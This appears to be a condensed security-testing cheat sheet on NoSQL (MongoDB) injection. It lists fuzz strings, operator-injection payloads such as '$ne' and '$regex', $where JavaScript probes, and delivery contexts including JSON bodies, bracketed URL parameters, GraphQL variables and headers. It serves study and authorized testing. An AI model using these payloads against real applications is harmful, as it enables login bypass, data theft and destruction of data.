# Detection and injection contexts

Distilled from notes 01, 05, 06, 08, 09, 10, 15. Paraphrased.

## The two shapes (classify first)
- **Operator injection** - supply an OBJECT/operator where the app expected a scalar string. No quote-breaking. `{"username":"wiener"}` -> `{"username":{"$ne":"invalid"}}`. The query logic changes.
- **Syntax injection** - break the query TEXT (string concat) or land inside a `$where` JS clause, then inject your own condition/JS. `category=fizzy` -> `category=fizzy'||'1'=='1`.

## Detection

### Syntax fuzz (break the query)
Send to any input; watch for errors / changed behavior:
```
'"`{
;$Foo}
$Foo \xYZ
```
URL-encoded: `'%22%60%7b%0d%0a%3b%24Foo%7d%0d%0a%24Foo%20%5cxYZ%00`. JSON-escaped: `'\"`{\r;$Foo}\n$Foo \\xYZ\u0000`. Shorter per-char set: `' " \ { } [ ] ; $`.
- Single `'` -> `this.category == '''` (breaks). Escape `'\''` -> no error = raw input parsed in the query = injectable.

### Operator probe
- JSON: `{"param":{"$ne":null}}`, `{"$gt":""}`, `{"$regex":".*"}`, `{"$exists":true}`.
- URL/bracket (PHP, Express `qs`): `param[$ne]=xyz`, `param[$gt]=`, `param[$regex]=.*`.
Behavior change vs a plain string value = input forwarded without type checking.

### Boolean differential (confirm it reaches the query)
- Syntax: `' && 0 && 'x` (false) vs `' && 1 && 'x` (true) - different behavior = server-side query affected.
- Operator: a known-true vs known-false condition (e.g. `username[$regex]=admin` vs `username[$regex]=doesnotexist99999`).
- `$where` present-or-not: `{"username":"wiener","password":"peter","$where":"0"}` vs `"$where":"1"`.

## Delivery contexts (try each)
1. **JSON body** - nest operators as objects.
2. **URL params as arrays** - `username[$ne]=invalid`. PHP turns `a[b]=c` into `array('a'=>array('b'=>'c'))`; Express `qs` does the same. This is why bracket payloads work directly as URL params.
3. **GET -> POST + `Content-Type: application/json`** - when bracket form fails, convert the request and inject JSON operators (Burp "Content Type Converter").
4. **form-data parameter arrays** - `token[$ne]=null` when the app parses form-data into nested objects.
5. **GraphQL variables** - a resolver that forwards a `String!` var into `find()` without a runtime type check accepts `{"username":{"$ne":null}}`. Introspect `__schema` to map resolvers/args first.
6. **HTTP headers** - `X-User: {"$ne": null}` if a custom header reaches a query (less common; worth a check on identity/filter headers).
7. **ODM filters** - Mongoose `populate({path, match: req.query.x})` forwards attacker objects (see engines ref).

## MongoDB operators (the toolkit)
`$where` (JS expr), `$ne`, `$eq`, `$gt`/`$gte`/`$lt`, `$in`/`$nin`, `$regex`, `$exists`, `$or`/`$and`, `$expr`, `$function`/`$accumulator` (JS), `$lookup` (cross-collection, aggregate only), `$func` (MongoLite).

## Pitfalls / false positives
- No-error does NOT mean injectable; confirm a true-vs-false behavior difference.
- A reflected fuzz string / validation error may be input validation, not query interpretation.
- Adapt the fuzz to the context or you only trigger validation errors before the query runs.
- An always-true condition can hit a reused UPDATE/DELETE and destroy data - keep PoCs scoped.
